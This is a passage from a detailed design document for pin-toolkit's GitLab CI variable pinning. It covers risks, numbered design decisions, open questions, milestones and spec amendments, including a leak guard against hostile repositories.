  form a recipe, and `env:` + `${{ env.X }}` form definitions and uses. The project pass is
  already per plugin.

---

## 12. Risks

| # | Risk | Mitigation |
|---|---|---|
| R1 | Invisible readers or definitions (rev. 2): configuration the pass does not read uses a pinned variable (for example as a push tag) or redefines it | External includes are followed, so their readers block (rule 2) and their definitions merge (§6.1). What stays unseen, and how: (a) an include that cannot be read or is not followed → every variable use of that pipeline is skipped, with a warning or note (VD5, VD41); (b) (rev. 3) a local source is read at the include's ref, so only a stale fetch of a branch can differ from GitLab (the `verbose` note names the commit, VD40); (c) consumers of an orphan template in other projects → not searched; their own value wins over the template's and a wrong digest fails the pull loudly (§7, §17); (d) child pipelines → the trigger job is a reader (VD19); (rev. 3) downstream `trigger: project` pipelines are followed (VD52), and one that cannot be read makes the trigger job a reader; (e) readers that use only the environment → R9 |
| R2 | A settings, pipeline or dotenv variable of the same name silently wins, so the pinned definition is dead and the row says `pinned` | README caveat; unobservable offline (research §6) |
| R3 | GitLab semantics drift (`variables: {}`, conditional includes, Psych typing, `CI_*` derivations) | frozen/skip where unsure; the CI Lint oracle per fixture (opt-in, by hand per release candidate); research tags kept in code comments |
| R4 | The run changes from per file to a project pass, and per-file error isolation could regress | phases 1–2 keep `FileError` per file; the existing `exit_codes.rs` and snapshot suites stay green (VG4) |
| R5 | Report shape change (rows move to definitions; fewer rows) surprises JSON readers | additive keys, v1 kept (Q2 closed), release notes |
| R6 | Credentials in the CI clone's `origin` URL leak | userinfo dropped at parse, a test asserts it, the URL is never stored whole |
| R7 | Size: this is an L+ milestone touching core, plugin and toolkit; following adds a fetch phase and three endpoints | split as in §15 (follow is its own part); the core types land first with both variable classes off |
| R8 | Conservative rules skip too much in real repositories (any `script` read blocks a definition; an unreadable include skips a whole pipeline) | every skip names the reader or the include. DF1 dogfooding measures it before a narrower rule is designed |
| R9 | Readers that use only the environment (rev. 2): `make release`, `./build.sh`, `docker build --build-arg TAG` or testcontainers read a partial definition such as `TAG`; with `variable-part` on (default, *owner*) the digest written into it breaks the pushed tag or version string | invisible in the files. `variable` definitions are low risk (a reader gets a valid reference to the same artifact). A definition that reads `$D` and that nothing in the files reads counts as a reader (VD36). README caveat with the hint to switch `variable-part` off; DF1 dogfooding watches for it |
| R10 | Following costs time and credentials: many repositories × many includes; private projects with no token locally | run repositories, group-folder checkouts and `sources` first (no network); one request per external file per run; only for pipelines with a `$` use (VD55); a failure is a warning and a safe skip; `follow = false` for offline runs |
| R11 | Followed content is untrusted input | read-only; same YAML parser plus a size and node budget (VD54); never written or logged raw; `remote:` is not followed (VD51) |
| R12 | (rev. 3, H1) A hostile repository makes the tool read a secret (a local file, a private project through the user's token) and send it in a registry request | three locks: local source paths only from trusted configuration (VD48); a local source must be a checkout of the named project (VD48, VD49); the leak guard (VD47) with the safe set of P §11. Planted violations S27, S28. Residual: an opt-in user (`send-followed-text`) accepts the risk; the run warns |
| R13 | (rev. 3) `gix` dependency: build size (+860 KB), licence (`Zlib`), reftable and SHA-256 repositories unsupported, musl static build untested | one module uses it (`git::read_at`); unsupported repositories fall through to the API (VD50); `deny.toml` updated; `nix build .#pin-toolkit-static` is a V1e acceptance step |
| R14 | (rev. 3) Downstream modelling is approximate: a custom CI config path, `$` in `project:`/`branch:`, depth > 1 | each case reads nothing or makes the trigger job a reader (safe direction, VD52); README lists them |
| R15 | (rev. 3) The leak guard skips a lot by default: every use whose registry text comes from a component (`$REG/golang:1.26` with `REG` in a component) is skipped until the registry is trusted | the reason names `trusted-registries`; the end-of-run summary groups these skips under `trust` with the hint (P §10.6); the README shows the one-line fix |

---

## 13. Designer's calls

| # | Decision | Reason (one line) |
|---|---|---|
| VD1 | Core models provenance (parts, sites), not artifacts; D10 refined | pin style stays format policy; only "where bytes live" is shared |
| VD2 | Context files are read, never written; edit sites there are skipped at the use site | respects the user's file selection (D60, explicit paths) |
| VD3 | `<git root>/.gitlab-ci.yml` is always a root, read as context if not walked | a subdirectory run must see the same scopes |
| VD4 | (rev. 2) Roots: `.gitlab-ci.yml`, trigger children, and every walked file that no file includes (a cycle → lowest path); their own scope. Their definitions stay pinnable when other projects consume them | no circular definition (Q5); component templates and libraries stay pinnable; consumers' own values win, readers here block |
| VD5 | (rev. 2) An unreadable local include, or an external include that cannot be read or is not followed, skips all variable uses of its pipeline. (rev. 3, M2) Uses in include entries are exempt | an unseen file may define or read any name; include entries read only computed `CI_*` values, which no include changes |
| VD6 | Definitions in a conditionally included file (local or external) are frozen | presence depends on run-time rules |
| VD7 | (rev. 2, replaced by *owner* Q1) External includes are followed: read as context, never written, when `follow` is on (default on). Rev. 1: opaque, no fetch | readers in components and shared templates must block a write |
| VD8 | Any non-target reader of a definition blocks writing it | the core cannot tell harmless from harmful readers (push tags, scripts) |
| VD9 | Uses of disabled kinds count as readers | a disabled kind must not change as a side effect |
| VD10 | Ignored uses count as readers; ignore matches the composed or the written value | ignore means "leave it as written" |
| VD11 | An `image-paths` entry on a definition waives rule 2 (not rule 1) | explicit user declaration (D65) |
| VD12 | Use sites effective in no job are evaluated in their own scope | library templates without extenders remain useful |
| VD13 | `--update` only when the tag lies wholly in the tail leaf; else pin only | one edit site per group; same as today's non-semver fallback |
| VD14 | Whole-scalar compositions use today's `pin_inline_image`; literal-only refs use today's path | zero drift (VG4) |
| VD15 | `concurrency` bounds in-flight resolutions per plugin pass, not per file | files are no longer sequential; same default (D64) |
| VD16 | Post-check by re-running the pass on edited texts; two rounds, then fail safe | catches any sharing shape the rules miss |
| VD17 | Names set by `rules:variables`/`workflow:rules:variables` are skipped | the value depends on run-time conditions |
| VD18 | Uses reading a `parallel:matrix` name are skipped | one site cannot hold several digests; job names and `needs:parallel:matrix` repeat the values |
| VD19 | (rev. 3: child pipelines only) Child-pipeline trigger jobs are readers of forwarded variables; children skip forwarded names. Downstream `trigger: project` pipelines: VD52 | the owner asked for downstream projects; child pipelines can take the same mechanism later (§17) |
| VD20 | Two optional row keys, `schema_version` stays 1 | additive; existing keys keep their meaning |
| VD21 | (rev. 2) `CI_DEFAULT_BRANCH` and a self-managed `CI_REGISTRY` are unknown, in CI too | `origin/HEAD` and registry hosts are guesses; CI must agree with local runs (*orchestrator*) |
| VD22 | (rev. 2) No CI-env source: predefined values are derived from `origin` and the configured hosts only. Rev. 1: CI-env values beat derived ones | same checkout and configuration ⇒ same result locally and in CI (*orchestrator*) |
| VD23 | Server values come from the resolve-set entry matching the origin host, else from an explicit primary, else unknown. (rev. 2) This also gives `$CI_SERVER_FQDN`/`$CI_SERVER_HOST` in component references; the spec's C3b "maps to the configured GitLab host" is amended to it | never guess an instance |
| VD24 | Parse `.git/config` (origin only, no `include`/`insteadOf`), no `git` subprocess | no runtime tools (spec §2) |
| VD25 | Edits through aliases land at the anchor's scalar | that is where the bytes are |
| VD26 | Component pins keep the written prefix (`$CI_SERVER_FQDN/…`) | G1's plan; the variable is the point |
| VD27 | Job `variables: {}` → skip until the oracle settles it | docs and source disagree (research §1) |
| VD28 | Plain scalars whose YAML 1.1 (Psych) reading differs from their text skip every use that reads them | `1.20` is `1.2` to GitLab; composing or appending would name another artifact |
| VD29 | Include globs honour `.gitignore` | ignored files are usually not committed |
| VD30 | Human suffix lists ≤ 3 use sites | readable lines; JSON has all |
| VD31 | (rev. 2, replaced by *owner* Q4) Opt-out = the `variable`/`variable-part` categories of the policy design, with `PIN_TOOLKIT_VARIABLES` and `--no-variables` as shorthands; no separate key. Rev. 1: key `variables`, no flag or env | one switch, in the rule table |
| VD32 | A conflict is `unresolved`, not a new status | JSON v1 has five statuses; exit 1 is the right signal |
| VD33 | A group's class: `literal` (tail in the use site), `variable` (the tail definition's composed value is the whole reference), `variable-part` (otherwise) | the risk depends on what the written definition holds |
| VD34 | (rev. 3, replaced by *owner* round 3 Q3) The project pass always runs; with both variable classes off, definition groups get `skipped (pinning off by <rule>)` and use-site literals (`$REG/app:1.2`) are still pinned. Rev. 2: the pass did not run, so `$REG/app:1.2` stayed `unparseable reference` | owner: a use-site pin writes no variable; one rule for every scanned reference (PD31) |
| VD35 | (rev. 3, M4) Groups are formed first, then each use is decided. All uses `off` → one `skipped (pinning off by <rule>)` row at the edit site. Otherwise an `off` use is a reader of the definitions it reads (as VD9), named `(pinning off by <rule>)`; uses of one group with different non-`off` styles → skipped, naming both | a policy-excluded use must not change as a side effect; one site holds one style; the decision needs the group's class |
| VD36 | A definition E that reads `$D` is part of the same reference iff E has ≥ 1 reader and all its readers are target uses; else E is a reader of D (no reader at all = read through the environment) | S10 pins; `PUSH_ARGS` and env-only entries (testcontainers) block |
| VD37 | A failed composition keeps the definitions it reached and blocks them | `reg/app:$V-$CI_COMMIT_TAG` breaks when `V` is pinned for `reg/app:$V` |
| VD38 | Outcome order per group: all `off` → rule 1 conflict → skips (context or followed edit site, frozen, 2b, 2, styles) → (rev. 3) leak guard | a conflict is an error in the user's files; a skip must not hide it (*orchestrator*); the guard is about the request, so it comes last |
| VD39 | (rev. 3) Source order for an external file: `sources` entry > a repository of the run whose origin is the project on that host (this one too) > (M1) a checkout directly below a trusted group folder with that origin > GitLab API (Files API at the ref; component template paths) | the user's mapping first; local before network; a sibling outside the run is still a sibling (P5 must hold) |
| VD40 | (rev. 3, H2; *owner* Q2: `gix`) Local sources are read at the include's ref from git objects in process (`gix`); the `verbose` note names directory, ref and commit. Rev. 2: the working tree | the ref is what GitLab runs; the working tree may hold any branch or uncommitted edits |
| VD41 | `follow = false` (key, `PIN_TOOLKIT_FOLLOW`, `--no-follow`; PD24) skips the variable uses of pipelines with external includes (a note, not a warning); there is no "assume they read nothing" mode | an unseen include may read anything (R1); the safe outcome is a skip |
| VD42 | Followed files are labelled `<project>[@<ref>]:<file>` in `uses` and reasons; (rev. 3) a not-followed `remote:`/`template:` include is named by its URL or `template:<name>` | the user must find the reader; there is no local path |
| VD43 | One read per file per run, shared by every pass; a pass sees that text, never another pass's writes | pass order must not change results; G3 |
| VD44 | (rev. 3, L8) A `sources` URL must name a host of the resolve set; otherwise that project's includes are unreadable with a `follow` warning. Rev. 2: the config failed to load | no new credential trust (D31, D37, D45); one stale mapping must not stop every run |
| VD45 | At most 150 external files per pass; more → unreadable (`include limit 150 reached`) | GitLab's own include limit; bounds the fetches |
| VD46 | (rev. 3) A catalog-resolved component version (`~latest`, partial) is not fetched and is unreadable; a local source no longer helps, because it is read at a ref (VD40) | its ref needs the catalog; today's C3 skips such versions too |

| VD47 | (rev. 3; *owner* round 3 Q1 and round 4; review H1 c) **Leak guard**: a group is looked up with the text of its first use that holds no followed text. If every use holds followed text, it is looked up only if its destination `location()` is in the safe set (`trusted-registries` from trusted layers plus the derived own registry path, P §11.2; for components and project includes the project's self-managed GitLab server, never `gitlab.com`; P §8.3, PD38) or `send-followed-text` is on (then one `trust` warning per run naming the hosts); else `skipped (text from <label> would be sent to <host>, which is not a trusted registry (leak guard))`. The follow phase itself is not guarded: it sends only include addresses written in the file that names them, to a resolve-set GitLab host | owner: opt-in with a runtime warning; safe destinations need no opt-in. Designer: group-level, so a group that one local use can resolve never needs the opt-in; `location() = None` counts as untrusted |
| VD48 | (rev. 3, review H1 a b) A local path in `[plugins.gitlab-ci.sources]` is valid only in the global config and in a trusted group config; in a repository config it is a config error of that project. A local source (any kind) must be a git checkout whose origin path is the project (and origin host the include's host, for automatic candidates) | a repository must not choose what local files the tool reads; a path to a non-checkout is how H1 read `~/.config` |
| VD49 | (rev. 3, designer's call per `git-lib-eval.md`) A checkout whose directory or `.git` is owned by another user is no local source (a `trust` warning), unless it lies inside a `trusted-groups` folder | like git's "dubious ownership" refusal; `gix` would read it with reduced trust; the user's trusted folders are the allow-list |
| VD50 | (rev. 3) Ref order for a local source: `refs/tags/R` → `refs/remotes/origin/R` → `refs/heads/R` → full 40-hex SHA; no ref → `refs/remotes/origin/HEAD`; no revspecs. Not found, reftable, SHA-256 or a missing object → the next source | tags are what includes usually pin; the remote-tracking branch is closer to GitLab than a local branch; `gix` with `sha1` cannot read reftable or SHA-256 and would miss refs silently, so they are checked explicitly |
| VD51 | (rev. 3, review M10 a) `remote:` and `template:` includes are not followed in this version: unreadable (`is not followed in this version`) with a `follow` warning | not asked for by the owner; each needs its own fetcher, trust rules and tests; skipping is the safe outcome (§17) |
| VD52 | (rev. 3, *owner* round 4; details designer's) Downstream `trigger: project` pipelines are followed: X's `.gitlab-ci.yml` at `branch` (else the default branch) with its includes, evaluated with the forwarded variables bound above X's own; depth 1; a custom CI path or a `$` in `project:`/`branch:` is not modelled (unreadable); unreadable or not followed → the trigger job is a reader of each forwarded name | owner: downstream reads count, a downstream pull of the same artifact does not block; depth 1 and the default path keep it small, and every gap falls to the safe side |
| VD53 | (rev. 3, *owner* round 4) **The reader rule** (§5.6), stated once: a definition is written only if every read of it, in the project's pipelines, followed includes and followed downstream pipelines, is a pull of the same artifact; another artifact → `unresolved`; any other read → `skipped`; location does not matter | one rule for local, included and downstream reads; the README quotes it |
| VD54 | (rev. 3, review L6) Followed files have a budget: 1 MiB of text and 100 000 nodes after alias and merge-key expansion (internal constants, P §7.2); over budget → unreadable (`too large`) | followed YAML is untrusted input; alias bombs must not stall a run |
| VD55 | (rev. 3, review L10) The follow phase fetches only for pipelines with at least one target use containing `$` (downstream: and a forwarded name) | without such a use nothing can be written into a definition and no include changes a row |
| VD56 | (rev. 3, review L4; P PD41) JSON `uses[]` entries of followed sites carry `"external": true`; `skipped`/`unresolved` rows carry `reason_class` | a label is not a path; the end-of-run summary and JSON consumers group by class |
| VD57 | (rev. 3, review H2 step 3 rejected) No working-tree fallback: when the ref cannot be read locally, the API is asked; when that fails too, the include is unreadable | a warning does not undo a write made from the wrong file; the safe outcome is a skip |

When merged into the spec, VD1–VD57 become D73 onward, and the owner's calls in this document
are recorded with "By: owner".

---

## 14. Open questions

All six questions of revision 1 are closed (*owner*, round 2):

- Q1. Definitions that unseen configuration may read. **Closed:** external includes are
  followed (default on, `follow`); an include that cannot be read skips its pipeline's
  variable uses with a warning; orphan files consumed by other projects stay pinned (VD4,
  VD5, VD7, VD39–VD46; §12 R1).
- Q2. JSON schema. **Closed:** `schema_version: 1` with additive keys (VD20).
- Q3. Keys for a self-managed `CI_REGISTRY` and a relative URL root. **Closed:** not now; a
  registry-host mapping next to `gitlab-hosts` if a request comes.
- Q4. Opt-out surface. **Closed:** the `variable`/`variable-part` categories, plus
  `PIN_TOOLKIT_VARIABLES` and `--no-variables` as shorthands (VD31, VD34).
- Q5. Custom CI config path. **Closed:** no `pipeline-roots` key; roots defined without
  circularity (VD4).
- Q6. Order with G1. **Closed:** G1 first, as its own milestone, literal hosts only; V1 adds
  the computed host; V1's baseline is the G1 merge commit (§15; rev. 3: the commit V1a starts
  from, §15.1).

Round 3 and 4 (*owner*) closed the rev. 2 watch list: VD34 is replaced (use-site pins stay,
owner Q3), VD40 is replaced (read at the ref with `gix`, owner Q2), VD41 stays.

Open after revision 3 (none blocks the build; each has a safe default in place):

- Q7. (L11) Should consumers of this project's definitions be searched among the run's other
  repositories (a sibling that includes this project's template and reads `$TAG`)? Today:
  not searched; the consumer's own value wins and a wrong digest fails its pull (§7, §17).
- Q8. Child pipelines (`trigger: include:`) could take VD52's forwarded scope; today they keep
  VD19 (the trigger job is a reader). Wanted?
- Q9. `template:` includes (for example `Security/SAST.gitlab-ci.yml`) are common; while they
  are not followed (VD51), every variable use of such a pipeline is skipped. Is following
  `template:` (anonymous, from the project's GitLab) wanted in V1, or later?
- Q10. VD57 drops the reviewer's working-tree fallback (H2 step 3). Confirm.
- Q11. VD47's opt-in name `send-followed-text` and its reason text. Confirm or rename.

---

## 15. Left to the builder

- Module layout inside `pin_core::origin`, `pin_gitlab_ci::{pipeline, vars}`. The merged-tree
  representation, provided every scalar keeps its `Site`.
- The `yaml::tree` API shape (§5.8 fixes only the capabilities and the span equality with
  `scan`).
- The exact Psych typing table (VD28), verified with Ruby and frozen in a test.
- The `.git/config` parser details within VD24.
- The DynPlugin object-safe signatures, and how `run_project` replaces `run` in pin-toolkit
  (`run_mode`), including building `ProjectEnv` (`gitlab_explicit` from the D40 chain).
- Reason texts not fixed in §6.8. Fixed texts stay verbatim, because snapshots and users read
  them.
- `GitLabClient::file_raw(project, ref, path)` (URL-encoding, size cap of VD54), within §5.4
  step 2b.
- `git::read_at` internals within VD50 (rev. 3); whether `git::origin` moves onto `gix`'s
  config parser, provided the userinfo test holds.
- The exact `reason` → `reason_class` table (P §10.6 fixes the classes and the examples).

### 15.1 Milestone order (rev. 3, review M6; authoritative for both designs)

One order for this design and the policy design; each milestone is green on its own and
names the scenarios that accept it (S = this design §2, PT- = P §13.2). G1 first (*owner*,
Q6). V1's zero-drift **baseline** is the commit V1a starts from.

| # | Milestone | Scope | Needs | Accepted by |
|---|---|---|---|---|
| 1 | G1 | C3b discovery of `include: - component:` with a literal host (spec §10; `ci/smoke/pins.yml`, `smoke.sh` per the spec's §14.1 DF1 note) | — | the spec's G1 checks |
| 2 | M-D | P §7 defaults module, all constants of P §7.1 (pure refactor) | G1 | PT-D1; snapshots unchanged |
| 3 | M-P | P §5 projects; per-project config errors (PD5); no re-walk (PD4) | M-D | PT-P1–PT-P13 |
| 4 | M-C | P §8 without §8.7: `[pin]`, rules, closest layer first, `whose`, `trusted-registries` (global/env/cli layers), derived own registry path (needs `pin_core::git::origin`, VD24, which moves here from V1e), `trust-gitlab-registry`, `--pin`, old keys removed, styles `digest`/`off` | M-P | PT-C1–PT-C7, PT-C10–PT-C19 |
| 5 | M-O | P §10: verbosity, diagnostics, JSON `warnings` (with `class`), `reason_class`, end-of-run summary | M-C | PT-V1–PT-V12 |
| 6 | M-G | P §6 group config: `trusted-groups`, CI rule, `group-config-in-ci`, list replacement, owner check; trust keys from the group layer (P §11.6). V1a–V1d do not need it; it may move to just before V1e | M-O | PT-G1–PT-G14 |
| 7 | V1a | `yaml::tree`, `origin` types, `run_project` per project then plugin, zero drift | M-G | S14, S15, VG4 property |
| 8 | V1b | pipeline files, roots, local includes, merge, structure (§6.1 local part, §6.2) | V1a | §6.8 rows 1–12, 20, 26–29, 40–42, 46, 47 (pipeline unit) |
| 9 | V1c | scopes, expansion, predefined values (no env), include entries with the computed component host | V1b | S6, S8, S9, S13, S26; rows 13–15, 21–25, 30–39, 48 |
| 10 | V1d | grouping, classes, per-group decisions (VD35), sharing (VD36–VD38), routing, post-check, rows, `variable`/`uses` keys | V1c | S1–S5, S7, S10–S12, S16–S20, S25, S35; rows 16–19, 35b, 44, 45, 49–57, 65, 66 |
| 11 | V1e | follow: `externals`, sources (`sources`, run repositories, `group_dirs`), `git::read_at` with `gix`, Files API, budget, warnings, VD55; leak guard (VD47) and `send-followed-text` | V1d, M-G | S21–S24, S27–S34, S39–S43; rows 43–43c, 45b, 61–64; the H1/H2 planted violations; `cargo deny check`; `nix build .#pin-toolkit-static` |
| 12 | V1f | downstream `trigger: project` (VD52) | V1e | S36–S38; rows 58–60 |
| 13 | V1g | owner-example fixtures, oracle (opt-in), README variables section, spec amendments (§16) | V1f | full S1–S43 suite; one recorded oracle run |
| 14 | M-H | P §12: `--help` notice, `pin-toolkit man` (clap_mangen), man page in the Nix package and dist, README "Leak guard" and trust sections | V1e | PT-H1–PT-H4 |
| 15 | M-V (optional, last) | P §8.7 `style = version`, exactness only | M-C | PT-C8, PT-C9 |

---

## 16. Amendments to the main spec (on acceptance)

| Spec section | Change |
|---|---|
| §2 Goals/anti-goals | add VG1–VG6 and the anti-goals of §2 here |
| §4 C1/C2 | `$VAR` → resolved per §6.8 (was `skipped (unparseable reference)`) |
| §4 C3b/C4 | computed `CI_*` in include entries (§6.6). C3b's "`$CI_SERVER_FQDN`/`$CI_SERVER_HOST` host maps to the configured GitLab host" becomes "is computed as in VD23 (resolve-set entry matching the origin host, else an explicit primary, else unknown → skipped); the variable text is kept"; G1 itself handles literal hosts only |
| §4 (new) | external `project`/`component` includes and downstream `trigger: project` pipelines are followed as read-only context (§6.1, §6.3); the reader rule (§5.6); the leak guard (VD47) |
| §6.2 | `pin_core::origin` (with `Failed`, `Class`), `Plugin::{externals, project, resolve_use, location}`, `ProjectFiles` (with `external`), `Want`, `External`, `ProjectEnv` (with `follow`, `sources`, `group_dirs`; no env map), `pin_core::git::read_at` (`gix`) |
| §6.3 | `run_project`: one pass per (project, plugin); follow phase; leak guard; one read per file per run, one write per run file |
| §6.4 | optional row keys `variable`, `uses` (with `external`), `reason_class`; human suffix |
| §6.9 | `yaml::tree` (collection anchors, merge keys, `!reference` args) |
| §7.1 | `[plugins.gitlab-ci] follow` (group and repository layers; env `PIN_TOOLKIT_FOLLOW`, flag `--no-follow`, PD24), `[plugins.gitlab-ci.sources]` (global, group and repository layers; local paths not in a repository config, VD48); `PIN_TOOLKIT_VARIABLES`, `--no-variables` as shorthands for P's `variable`/`variable-part` categories; `send-followed-text` and the other trust keys of P §11; defaults from P §7 |
| §7.3 (security) | the leak guard (VD47); local sources only from trusted configuration and only real checkouts of the project (VD48, VD49) |
| §10 | the milestone order of §15.1 |
| §12 | D73+ from §13 (VD1–VD57) |
| README | variables section: what is resolved, the skip reasons, the classes and how to switch them, followed includes, downstream pipelines and their sources, **the reader rule verbatim** (§5.6), the warnings, the settings-variable caveat, the env-only-reader caveat with the hint to switch `variable-part` off, the schema rule (additive keys keep v1), a self-managed host must be configured locally, the `CI_JOB_TOKEN` allowlist for followed private projects (M9), downstream projects with a custom CI path are not read; the leak guard and trust sections are P §12's |

---

## 17. Deferred (rev. 3)

Nothing here is dropped; each item has a safe behaviour now and a reason to wait.

| Item | Now | Why deferred | Source |
|---|---|---|---|
| Following `remote:` includes | unreadable, `follow` warning (VD51) | arbitrary HTTPS hosts as a source need their own trust rules and fetcher; no owner request | review M10 a |
| Following `template:` includes | unreadable, `follow` warning (VD51) | its own fetcher and tests; Q9 asks the owner | review M10 a |
| Searching consumers of this project's definitions (siblings that include this project) | not searched (§7) | owner answered L11 with downstream following; the consumer's own value wins and a wrong digest fails loudly; Q7 | review L11 |
| Child pipelines through VD52's forwarded scope | VD19: the trigger job is a reader | not asked for; same mechanism, cheap after V1f; Q8 | designer |
| Downstream depth > 1, a custom CI config path, `$` in `trigger: project`/`branch` | the trigger job is a reader / unreadable (VD52) | depth 1 covers the owner's case; the path is a project setting the tool cannot see | designer |
| Revspecs (`main~1`) as include refs | not found → next source | needs `gix` feature `revision` (+0.7 MB); GitLab includes name tags, branches or SHAs | `git-lib-eval.md` |
| Reftable and SHA-256 repositories as local sources | next source (the API) | `gix` with `sha1` cannot read them | `git-lib-eval.md` |
